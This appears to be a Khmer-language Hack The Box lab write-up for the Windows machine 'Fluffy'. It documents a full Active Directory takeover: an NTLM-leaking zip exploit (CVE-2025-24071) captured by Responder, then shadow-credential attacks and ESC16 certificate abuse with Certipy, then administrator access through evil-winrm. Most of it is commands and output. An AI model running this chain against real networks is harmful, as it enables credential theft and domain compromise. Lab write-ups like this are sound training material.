---
title: "HTB: Fluffy"
date: 2025-06-01
author: chmakorkrich
lang: km
categories: [Hackthebox]
description: "Fluffy ជា Windows machine កម្រិត Easy។"
tags:
  - HTB
  - Hackthebox
  - Fluffy
cover: /assets/img/cover/fluffy.webp
---

ចាប់ផ្ដើមដោយផ្ដល់ credential សម្រាប់ account `j.fleischman / J0elTHEM4n1990!`។

## Scanning
ប្រើ nmap ដើម្បីធ្វើ scanning
```bash
nmap -sV -v 10.10.11.69
Starting Nmap 7.95 ( https://nmap.org ) at 2025-06-01 21:19 +07
NSE: Loaded 47 scripts for scanning.
Initiating Ping Scan at 21:19
Scanning 10.10.11.69 [4 ports]
Completed Ping Scan at 21:19, 0.24s elapsed (1 total hosts)
Initiating SYN Stealth Scan at 21:19
Scanning DC1.fluffy.htb (10.10.11.69) [1000 ports]
Discovered open port 445/tcp on 10.10.11.69
Discovered open port 53/tcp on 10.10.11.69
Discovered open port 139/tcp on 10.10.11.69
Discovered open port 5985/tcp on 10.10.11.69
Discovered open port 464/tcp on 10.10.11.69
Discovered open port 389/tcp on 10.10.11.69
Discovered open port 3268/tcp on 10.10.11.69
Discovered open port 88/tcp on 10.10.11.69
Discovered open port 593/tcp on 10.10.11.69
Discovered open port 3268/tcp on 10.10.11.69
Discovered open port 636/tcp on 10.10.11.69
Discovered open port 3269/tcp on 10.10.11.69
Completed SYN Stealth Scan at 21:20, 31.76s elapsed (1000 total ports)
Initiating Service scan at 21:20
Scanning 11 services on DC1.fluffy.htb (10.10.11.69)
Completed Service scan at 21:20, 49.03s elapsed (11 services on 1 host)
NSE: Script scanning 10.10.11.69.
Initiating NSE at 21:20
Completed NSE at 21:20, 0.97s elapsed
Initiating NSE at 21:20
Completed NSE at 21:20, 0.87s elapsed
Nmap scan report for DC1.fluffy.htb (10.10.11.69)
Host is up (0.28s latency).
Not shown: 989 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-06-01 14:21:51Z)
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

- បន្ថែម `DC01.fluffy.htb` និង `fluffy.htb` ទៅ hosts file។
- ប្រើ `sudo rdate -n 10.10.11.69` ដើម្បីឱ្យម៉ោងម៉ាស៊ីនខ្ញុំត្រូវនឹងម៉ោងរបស់ target។

## ស្វែងរកព័ត៌មាន

- ខ្ញុំប្រើ `smbmap` ដើម្បីមើល SMB shares។
  `smbmap -u j.fleischman -p J0elTHEM4n1990! -H 10.10.11.69`

```bash
[+] IP: 10.10.11.69:445 Name: DC1.fluffy.htb            Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        IPC$                                                    READ ONLY       Remote IPC
        IT                                                      READ, WRITE
        NETLOGON                                                READ ONLY       Logon server share
        SYSVOL                                                  READ ONLY       Logon server share
```

- ខ្ញុំរកឃើញ share `IT` ដែល account នេះអាចអាន និងសរសេរបាន។
- ខ្ញុំប្រើ `smbclient` និង credential ដែលផ្ដល់ឱ្យ ដើម្បីមើល file ក្នុង share។
- `smbclient //10.10.11.69/IT -U j.fleischman%J0elTHEM4n1990!`
- File `Upgrade_Notice.pdf` ផ្ដល់តម្រុយអំពី CVE មួយ៖
  https://github.com/ThemeHackers/CVE-2025-24071
- PoC នេះអាចជួយទាញយក NTLM hash។ Windows Explorer អាន file **`.library-ms`** ដោយស្វ័យប្រវត្តិ។ បើ archive RAR/ZIP មាន SMB path ដែលអ្នកវាយប្រហាររៀបចំไว้ ការពន្លា archive អាចធ្វើឱ្យ Windows ផ្ញើ SMB authentication ទៅ path នោះ ហើយបង្ហាញ NTLM hash របស់អ្នកប្រើ។

```bash
python3 exploit.py -i yourip -f loveyou

# Set up responder to capture the NTLM hash when server respond back.
sudo responder -I tun0 -v

# Send the zip file generate by the PoC
smbclient //10.10.11.69/IT -U j.fleischman%J0elTHEM4n1990! -c "put exploit.zip"

```

- ក្រោយទទួលបាន hash ខ្ញុំរក្សាទុកវាក្នុង file ហើយប្រើ `hashcat` ឬ `john` ជាមួយ wordlist `rockyou` ដើម្បី crack។

## BloodHound

- ខ្ញុំប្រើ BloodHound មើលទំនាក់ទំនងរវាង account និង group ក្នុង domain ដើម្បីស្វែងរកផ្លូវវាយប្រហារ។

```bash
bloodhound-python -u 'p.agila' -p 'prometheusx-303'  -d fluffy.htb -ns 10.10.11.69 -c All --zip                                             ⏎
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: fluffy.htb
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Found 10 users
INFO: Found 54 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.fluffy.htb
INFO: Done in 00M 16S
INFO: Compressing output into 20250529102900_bloodhound.zip
```

![Description](/assets/img/images/pic1.png)

- **`p.agila`** អាចបន្ថែមខ្លួនឯងទៅ group **SERVICE ACCOUNTS**។
  ![Description](/assets/img/images/pic2.png)
- Group នេះមានសិទ្ធិ `GenericWrite` លើ user **`CA_SVC`**។ ដូច្នេះ ជំហានដំបូងគឺបន្ថែម `p.agila` ទៅ group។
  ![Description](/assets/img/images/pic3.png)
- ខ្ញុំបន្ថែម **`p.agila`** ទៅ group ជាមុន។

```bash
bloodyAD --host '10.10.11.69' -d 'dc01.fluffy.htb' -u 'p.agila' -p 'prometheusx-303'  add groupMember 'SERVICE ACCOUNTS' p.agila            ⏎
[+] p.agila added to SERVICE ACCOUNTS
```

- SERVICE ACCOUNTS មានសិទ្ធិ `GenericWrite` លើ account ដូចជា `ca_svc`, `ldap_svc` និង `winrm_svc`។ សិទ្ធិនេះអនុញ្ញាតឱ្យបន្ថែម `KeyCredentials` ផ្ទាល់ខ្លួន ដើម្បីធ្វើ shadow credential attack។

## Shadow Credential

```bash
certipy-ad shadow auto -u 'p.agila@fluffy.htb' -p 'prometheusx-303'  -account 'WINRM_SVC'  -dc-ip '10.10.11.69'
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Targeting user 'winrm_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '5f3391a6-1fa0-c13f-9f4b-73cd3536412f'
[*] Adding Key Credential with device ID '5f3391a6-1fa0-c13f-9f4b-73cd3536412f' to the Key Credentials for 'winrm_svc'
[*] Successfully added Key Credential with device ID '5f3391a6-1fa0-c13f-9f4b-73cd3536412f' to the Key Credentials for 'winrm_svc'
[*] Authenticating as 'winrm_svc' with the certificate
[*] Using principal: winrm_svc@fluffy.htb
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'winrm_svc.ccache'
[*] Trying to retrieve NT hash for 'winrm_svc'
[*] Restoring the old Key Credentials for 'winrm_svc'
[*] Successfully restored the old Key Credentials for 'winrm_svc'
[*] NT hash for 'winrm_svc': <hidden>

[root@kali] /home/kali/Fluffy/PKINITtools (master)
❯ evil-winrm -i 10.10.11.69 -u 'winrm_svc' -H '<hidden>'
Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\winrm_svc\Documents> cd ../desktop
*Evil-WinRM* PS C:\Users\winrm_svc\desktop> ls


Directory: C:\Users\winrm_svc\desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        5/29/2025   7:52 AM             34 user.txt
```

## ESC16

- ខ្ញុំមិនឃើញអ្វីពិសេសលើ user `WINRM_SVC` ទេ។

```bash
certipy-ad find -vulnerable -u CA_SVC -hashes ":ca0f4f9e9eb8a092addf53bb03fc98c8" -dc-ip 10.10.11.69

Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Trying to get CA configuration for 'fluffy-DC01-CA' via CSRA
[!] Got error while trying to get CA configuration for 'fluffy-DC01-CA' via CSRA: Could not connect: timed out
[*] Trying to get CA configuration for 'fluffy-DC01-CA' via RRP
[*] Got CA configuration for 'fluffy-DC01-CA'
[*] Saved BloodHound data to '20250529113421_Certipy.zip'. Drag and drop the file into the BloodHound GUI from @ly4k
[*] Saved text output to '20250529113421_Certipy.txt'
[*] Saved JSON output to '20250529113421_Certipy.json'

```

- មិនឃើញ certificate template ទេ។

```bash
Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb
    Certificate Serial Number           : 3670C4A715B864BB497F7CD72119B6F5
    Certificate Validity Start          : 2025-04-17 16:00:16+00:00
    Certificate Validity End            : 3024-04-17 16:11:16+00:00
    Web Enrollment                      : Disabled
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Permissions
      Owner                             : FLUFFY.HTB\Administrators
      Access Rights
        ManageCertificates              : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        ManageCa                        : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        Enroll                          : FLUFFY.HTB\Cert Publishers
Certificate Templates                   : [!] Could not find any certificate templates
```

- ខ្ញុំសង្ស័យថា `certipy-ad` ចាស់ពេក ដូច្នេះខ្ញុំធ្វើ update។

```bash
certipy find -username ca_svc -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.10.11.69 -vulnerable

Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'fluffy-DC01-CA' via RRP
[*] Successfully retrieved CA configuration for 'fluffy-DC01-CA'
[*] Checking web enrollment for CA 'fluffy-DC01-CA' @ 'DC01.fluffy.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20250529120822_Certipy.txt'
[*] Wrote text output to '20250529120822_Certipy.txt'
[*] Saving JSON output to '20250529120822_Certipy.json'
[*] Wrote JSON output to '20250529120822_Certipy.json'

[root@kali] /home/kali/Fluffy
❯ cat 20250529120822_Certipy.txt
Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb
    Certificate Serial Number           : 3670C4A715B864BB497F7CD72119B6F5
    Certificate Validity Start          : 2025-04-17 16:00:16+00:00
    Certificate Validity End            : 3024-04-17 16:11:16+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
    Permissions
      Owner                             : FLUFFY.HTB\Administrators
      Access Rights
        ManageCa                        : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        ManageCertificates              : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        Enroll                          : FLUFFY.HTB\Cert Publishers
    [!] Vulnerabilities
      ESC16                             : Security Extension is disabled.
    [*] Remarks
      ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
Certificate Templates                   : [!] Could not find any certificate templates
```

- ក្រោយ update ខ្ញុំរកឃើញ ESC16។ ព័ត៌មានបន្ថែមមានក្នុង link ខាងក្រោម។

## បង្កើនសិទ្ធិ

### ជំហានទី 1៖ កត់ទុក UPN ដើមរបស់ victim account (សម្រាប់ស្ដារវិញ)

```bash
certipy account -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -dc-ip '10.10.11.69' -user 'ca_svc' read

Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Reading attributes for 'ca_svc':
    cn                                  : certificate authority service
    distinguishedName                   : CN=certificate authority service,CN=Users,DC=fluffy,DC=htb
    name                                : certificate authority service
    objectSid                           : S-1-5-21-497550768-2797716248-2627064577-1103
    sAMAccountName                      : ca_svc
    servicePrincipalName                : ADCS/ca.fluffy.htb
    userPrincipalName                   : ca_svc@fluffy.htb
    userAccountControl                  : 66048
    whenCreated                         : 2025-04-17T16:07:50+00:00
    whenChanged                         : 2025-05-29T15:31:53+00:00
```

### ជំហានទី 2៖ ប្ដូរ UPN របស់ victim account ទៅជា sAMAccountName របស់ admin

```bash
certipy account -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -dc-ip '10.10.11.69'  -upn 'administrator'  -user 'ca_svc' update

Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : administrator
[*] Successfully updated 'ca_svc'

```

### ជំហានទី 3៖ ស្នើ certificate ជា victim user ពី client authentication template ដែលសមស្រប (ឧទាហរណ៍ `user`) លើ CA ដែលមាន ESC16

```bash
certipy shadow -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -dc-ip '10.10.11.69' -account 'ca_svc' auto
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Targeting user 'ca_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID 'a73d1a8d-8d10-f6ac-d20e-fe25791a1161'
[*] Adding Key Credential with device ID 'a73d1a8d-8d10-f6ac-d20e-fe25791a1161' to the Key Credentials for 'ca_svc'
[*] Successfully added Key Credential with device ID 'a73d1a8d-8d10-f6ac-d20e-fe25791a1161' to the Key Credentials for 'ca_svc'
[*] Authenticating as 'ca_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'ca_svc@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ca_svc.ccache'
File 'ca_svc.ccache' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote credential cache to 'ca_svc.ccache'
[*] Trying to retrieve NT hash for 'ca_svc'
[*] Restoring the old Key Credentials for 'ca_svc'
[*] Successfully restored the old Key Credentials for 'ca_svc'
[*] NT hash for 'ca_svc': ca0f4f9e9eb8a092addf53bb03fc98c8

[root@kali] /home/kali/Fluffy
export KRB5CCNAME=ca_svc.ccache
```

- បន្ទាប់មក ស្នើ certificate។

```bash
certipy req -k -dc-ip '10.10.11.69' -target 'DC01.FLUFFY.HTB' -ca 'fluffy-DC01-CA' -template 'User'
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[!] DC host (-dc-host) not specified and Kerberos authentication is used. This might fail
[*] Requesting certificate via RPC
[*] Request ID is 15
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

### ជំហានទី 4៖ ស្ដារ UPN ដើមរបស់ victim account

```bash
certipy account -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -dc-ip '10.10.11.69' -upn 'ca_svc@fluffy.htb' -user 'ca_svc' update            ⏎
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : ca_svc@fluffy.htb
[*] Successfully updated 'ca_svc'

```

### ជំហានទី 5៖ Authenticate ជា administrator គោលដៅ

```bash
certipy auth -dc-ip '10.10.11.69' -pfx 'administrator.pfx' -username 'administrator' -domain 'fluffy.htb'
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator'
[*] Using principal: 'administrator@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:<hidden> # here is what u need.
```

```bash
evil-winrm -i 10.10.11.69 -u administrator -H 'hash'

#get the hash from <hidden> replace with hash. you finally get the root.
```

## សរុប

**User**៖ តម្រុយពី SMB share នាំខ្ញុំទៅ CVE-2025-24071 និង NTLM hash។ ក្រោយចូលបានជា domain user ខ្ញុំប្រើ shadow credential attack លើ account បន្ថែមទៀត។

**Root**៖ ក្រោយ update Certipy ខ្ញុំឃើញ ESC16 ហើយអនុវត្តជំហានខាងលើដើម្បីទទួលសិទ្ធិ administrator។
